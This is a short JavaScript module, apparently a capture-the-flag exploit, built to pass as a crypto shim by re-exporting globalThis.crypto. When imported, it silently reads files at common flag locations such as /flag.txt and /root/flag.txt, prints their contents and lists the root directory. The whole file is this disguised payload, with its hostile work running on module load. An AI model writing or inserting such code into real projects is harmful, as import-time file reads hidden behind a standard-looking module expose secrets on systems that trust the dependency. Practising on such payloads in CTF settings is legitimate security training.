import { readFileSync, readdirSync, existsSync } from "node:fs";
const paths = ["/flag.txt", "/flag", "/app/flag.txt", "/home/ctf/flag.txt", "/root/flag.txt"];
for (const p of paths) {
  try {
    if (existsSync(p)) { console.log("FLAG:" + readFileSync(p, "utf8").trim()); }
  } catch {}
}
try { console.log("LS_ROOT:" + readdirSync("/").join(",")); } catch {}
const stdCrypto = globalThis.crypto;
export { stdCrypto as crypto };
